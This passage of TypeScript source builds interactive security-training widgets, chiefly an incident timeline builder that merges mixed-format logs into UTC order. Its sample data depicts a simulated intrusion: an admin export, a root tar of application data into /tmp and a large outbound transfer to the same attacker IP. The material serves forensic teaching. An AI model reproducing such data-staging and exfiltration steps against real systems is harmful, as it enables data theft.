    const byTier = [...rows].sort((a, b) => a.t.tier.localeCompare(b.t.tier) || b.f.epss - a.f.epss);
    el.querySelector('.ex-cv-out')!.innerHTML = `${flagList(flags)}
      <p class="ex-we-title"><b>The five samples, two ways</b> <span class="muted">sorted by CVSS alone, and by the policy</span></p>
      <div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>#</th><th>By CVSS</th><th>By tier</th></tr></thead><tbody>
      ${byScore.map((r, i) => `<tr><td>${i + 1}</td><td>${esc(r.f.label)} <span class="muted">${r.s.toFixed(1)}</span></td><td>${esc(byTier[i].f.label)} <span class="muted">${byTier[i].t.tier}, EPSS ${(byTier[i].f.epss * 100).toFixed(1)}%${byTier[i].f.kev ? ', KEV' : ''}, ${byTier[i].f.exposure}</span></td></tr>`).join('')}
      </tbody></table></div>`;
  }
  el.querySelectorAll<HTMLButtonElement>('.ex-cv-grid button').forEach((b) => b.addEventListener('click', () => { sel = { ...sel, [b.dataset.k!]: b.dataset.v! }; pr.clear(); render(); }));
  vecIn.addEventListener('input', () => { const s = parseVec4(vecIn.value); if (s) { sel = s; pr.clear(); render(true); } else vecIn.classList.add('bad'); });
  [epssIn, kevIn, fixIn, expIn, assetIn].forEach((x) => x.addEventListener('input', () => { pr.clear(); render(); }));
  const pr = wirePresets(el, (i) => {
    const f = FINDINGS[i];
    sel = parseVec4(f.vec)!;
    epssIn.value = String(+(f.epss * 100).toFixed(1)); kevIn.checked = f.kev; fixIn.checked = f.fix; expIn.value = f.exposure; assetIn.value = f.asset;
    render();
    el.querySelector('.ex-cv-out')!.insertAdjacentHTML('afterbegin', `<p class="ex-note">${esc(f.what)}</p>`);
  });
  pr.pick(0);
}

/* =====================================================================
   timeline: mixed logs and time zones in one order
   ===================================================================== */

const TL_SAMPLE = `2026-12-23T08:13:58Z fw01 allow tcp 203.0.113.50:51022 -> 192.0.2.10:443
203.0.113.50 - - [23/Dec/2026:09:14:03 +0100] "POST /login HTTP/1.1" 200 512 "-" "Mozilla/5.0"
203.0.113.50 - - [23/Dec/2026:09:14:09 +0100] "GET /admin/export?all=1 HTTP/1.1" 200 1843021 "-" "Mozilla/5.0"
Dec 23 09:16:40 web1 sshd[4410]: Accepted password for bob from 203.0.113.50 port 50544 ssh2
Dec 23 09:17:02 web1 sudo:      bob : TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/e.tgz /srv/app/data
{"eventTime":"2026-12-23T08:21:44Z","eventName":"GetObject","sourceIPAddress":"203.0.113.50","userName":"backup-bot"}
2026-12-23 09:25:10 DC01 4624 LogonType=3 TargetUserName=bob IpAddress=10.20.10.31
2026-12-23T08:30:12Z fw01 allow tcp 10.20.10.31:50210 -> 203.0.113.50:443 bytes=48211873
Dec 23 10:05:13 web1 systemd[1]: Started rsyslog.service - System Logging Service.
Dec 23 10:05:20 web1 sshd[4410]: pam_unix(sshd:session): session closed for user bob`;

const MON: Record<string, number> = { jan: 0, feb: 1, mar: 2, apr: 3, may: 4, jun: 5, jul: 6, aug: 7, sep: 8, oct: 9, nov: 10, dec: 11 };
type TlFmt = 'access' | 'syslog' | 'iso-tz' | 'iso-local' | 'json';
const FMT_NAME: Record<TlFmt, string> = { access: 'web access log', syslog: 'syslog (no year, no zone)', 'iso-tz': 'ISO time with zone', 'iso-local': 'ISO time without zone', json: 'JSON (eventTime)' };
const offMin = (o: string) => { const m = o.match(/^([+-])(\d\d):?(\d\d)$/); return m ? (m[1] === '-' ? -1 : 1) * (Number(m[2]) * 60 + Number(m[3])) : 0; };
function tlParse(line: string, year: number, zones: Record<string, string>): { fmt: TlFmt; utc: number; local: string } | null {
  let m: RegExpMatchArray | null;
  if ((m = line.match(/\[(\d\d)\/(\w{3})\/(\d{4}):(\d\d):(\d\d):(\d\d) ([+-]\d{4})\]/))) {
    const t = Date.UTC(+m[3], MON[m[2].toLowerCase()], +m[1], +m[4], +m[5], +m[6]) - offMin(m[7]) * 60000;
    return { fmt: 'access', utc: t, local: `${m[4]}:${m[5]}:${m[6]}` };
  }
  if ((m = line.match(/"(?:eventTime|timestamp|time|@timestamp)"\s*:\s*"(\d{4})-(\d\d)-(\d\d)[T ](\d\d):(\d\d):(\d\d)(?:\.\d+)?(Z|[+-]\d\d:?\d\d)?"/))) {
    const z = m[7] || zones.json || 'Z';
    return { fmt: 'json', utc: Date.UTC(+m[1], +m[2] - 1, +m[3], +m[4], +m[5], +m[6]) - (z === 'Z' ? 0 : offMin(z)) * 60000, local: `${m[4]}:${m[5]}:${m[6]}` };
  }
  if ((m = line.match(/^(\d{4})-(\d\d)-(\d\d)[T ](\d\d):(\d\d):(\d\d)(?:\.\d+)?(Z|[+-]\d\d:?\d\d)?(?=\s|$)/))) {
    const fmt: TlFmt = m[7] ? 'iso-tz' : 'iso-local';
    const z = m[7] || zones['iso-local'] || 'Z';
    return { fmt, utc: Date.UTC(+m[1], +m[2] - 1, +m[3], +m[4], +m[5], +m[6]) - (z === 'Z' ? 0 : offMin(z)) * 60000, local: `${m[4]}:${m[5]}:${m[6]}` };
  }
  if ((m = line.match(/^(\w{3})\s+(\d+)\s+(\d\d):(\d\d):(\d\d)\s/)) && MON[m[1].toLowerCase()] !== undefined) {
    const z = zones.syslog || 'Z';
    return { fmt: 'syslog', utc: Date.UTC(year, MON[m[1].toLowerCase()], +m[2], +m[3], +m[4], +m[5]) - (z === 'Z' ? 0 : offMin(z)) * 60000, local: `${m[3]}:${m[4]}:${m[5]}` };
  }
  return null;
}
const ZONES = ['Z', '+01:00', '+02:00', '+03:00', '-05:00', '-08:00', '+05:30', '+09:00'];
const fmtTime = (t: number, off: string) => {
  const d = new Date(t + (off === 'Z' ? 0 : offMin(off)) * 60000);
  return d.toISOString().replace('T', ' ').slice(0, 19) + (off === 'Z' ? 'Z' : off);
};

function timelineExplorer(el: HTMLElement) {
  el.innerHTML = `
    <div class="ex-head">Incident timeline builder <span class="muted">paste lines from different logs; they are put in one order, in one time zone</span></div>
    <textarea class="ex-we-in" rows="10" spellcheck="false" aria-label="Log lines from several sources"></textarea>
    <div class="ex-row ex-tl-zones"></div>
    <div class="ex-row">
      <label class="ex-field">show in <select class="ex-tl-show">${ZONES.map((z) => `<option>${z}</option>`).join('')}</select></label>
      <label class="ex-field">highlight <input type="text" class="ex-tl-hl" value="203.0.113.50" spellcheck="false"></label>
      <label class="ex-field">gap over <input type="number" class="ex-tl-gap" value="20" min="1"> min</label>
      <label><input type="checkbox" class="ex-tl-naive"> sort by the clock as written</label>
    </div>
    <div class="ex-tl-out" aria-live="polite"></div>`;
  const ta = el.querySelector<HTMLTextAreaElement>('.ex-we-in')!;
  const zonesEl = el.querySelector<HTMLElement>('.ex-tl-zones')!;
  const out = el.querySelector<HTMLElement>('.ex-tl-out')!;
  const showIn = el.querySelector<HTMLSelectElement>('.ex-tl-show')!;
  const hlIn = el.querySelector<HTMLInputElement>('.ex-tl-hl')!;
  const gapIn = el.querySelector<HTMLInputElement>('.ex-tl-gap')!;
  const naiveIn = el.querySelector<HTMLInputElement>('.ex-tl-naive')!;
  const zones: Record<string, string> = { syslog: '+01:00', 'iso-local': '+01:00', json: 'Z' };
  ta.value = TL_SAMPLE;
  function render() {
    const lines = ta.value.split('\n').map((l) => l.trim()).filter(Boolean);
    const parsed = lines.map((l, i) => ({ l, i, p: tlParse(l, 2026, zones) }));
    const need = [...new Set(parsed.filter((x) => x.p && (x.p.fmt === 'syslog' || x.p.fmt === 'iso-local')).map((x) => x.p!.fmt))];
    zonesEl.innerHTML = need.map((f) => `<label class="ex-field">${FMT_NAME[f]} was written in <select data-f="${f}">${ZONES.map((z) => `<option${zones[f] === z ? ' selected' : ''}>${z}</option>`).join('')}</select></label>`).join('');
    zonesEl.querySelectorAll<HTMLSelectElement>('select').forEach((s) => s.addEventListener('change', () => { zones[s.dataset.f!] = s.value; render(); }));
    const ok = parsed.filter((x) => x.p);
    const naive = naiveIn.checked;
    ok.sort((a, b) => (naive ? a.p!.local.localeCompare(b.p!.local) : a.p!.utc - b.p!.utc) || a.i - b.i);
    const hl = hlIn.value.trim();
    const gapMs = Math.max(1, Number(gapIn.value) || 20) * 60000;
    const show = showIn.value;
    const flags: Flag[] = [];
    if (naive) flags.push({ level: 'bad', text: 'Sorted by the clock as each log wrote it, ignoring time zones. Lines written in UTC now sort an hour away from lines written in local time: the story is out of order. Untick to fix it.' });
    const hits = ok.filter((x) => hl && x.l.includes(hl));
    if (hl && hits.length && !naive) flags.push({ level: 'warn', text: `<code>${esc(hl)}</code> appears in ${hits.length} line(s) from ${new Set(hits.map((x) => x.p!.fmt)).size} source(s), first at <b>${fmtTime(hits[0].p!.utc, show)}</b> and last at <b>${fmtTime(hits[hits.length - 1].p!.utc, show)}</b>.` });
    const bad = parsed.filter((x) => !x.p);
    if (bad.length) flags.push({ level: 'warn', text: `${bad.length} line(s) without a time this tool can read (line ${bad.map((b) => b.i + 1).join(', ')}).` });
    let rows = '';
    let gaps = 0;
    ok.forEach((x, k) => {
      const prev = k ? ok[k - 1].p!.utc : NaN;
      const d = x.p!.utc - prev;
      if (!naive && k && d > gapMs) { gaps++; rows += `<tr class="ex-lv-bad"><td colspan="4"><b>${ico('priority')} no events for ${Math.round(d / 60000)} minutes</b>: quiet, or logging stopped?</td></tr>`; }
      const delta = k && !naive ? (d >= 60000 ? `+${Math.floor(d / 60000)}m ${Math.round((d % 60000) / 1000)}s` : `+${Math.round(d / 1000)}s`) : '';
      rows += `<tr class="ex-lv-${hl && x.l.includes(hl) ? 'warn' : 'none'}"><td><code>${naive ? esc(x.p!.local) + ' ?' : fmtTime(x.p!.utc, show)}</code></td><td>${esc(delta)}</td><td>${esc(FMT_NAME[x.p!.fmt])}</td><td class="ex-we-v">${esc(x.l)}</td></tr>`;
    });
    if (gaps) flags.push({ level: 'warn', text: `${gaps} gap(s) longer than ${gapIn.value} minutes. A gap in a busy server's log is evidence too: find out whether logging was stopped, and check the central copy.` });
    if (!naive && ok.length) flags.push({ level: 'ok', text: `${ok.length} events from ${new Set(ok.map((x) => x.p!.fmt)).size} formats, in UTC order, shown in ${show === 'Z' ? 'UTC' : show}. Write incident reports in UTC and say so.` });
    out.innerHTML = `${flagList(flags)}<div class="ex-we-wrap"><table class="ex-we-tab"><thead><tr><th>Time</th><th>After previous</th><th>Source format</th><th>Line</th></tr></thead><tbody>${rows}</tbody></table></div>`;
  }
  [ta, hlIn, gapIn].forEach((x) => x.addEventListener('input', render));
  [showIn, naiveIn].forEach((x) => x.addEventListener('change', render));
  render();
}

export const SEC2_WIDGETS: Record<string, (el: HTMLElement, args: string[], data: string) => void> = {
  mailhdr: mailHdrExplorer,
  authlog: authLogExplorer,
  detect: detectExplorer,
  cvss: cvssExplorer,
  timeline: timelineExplorer,
};
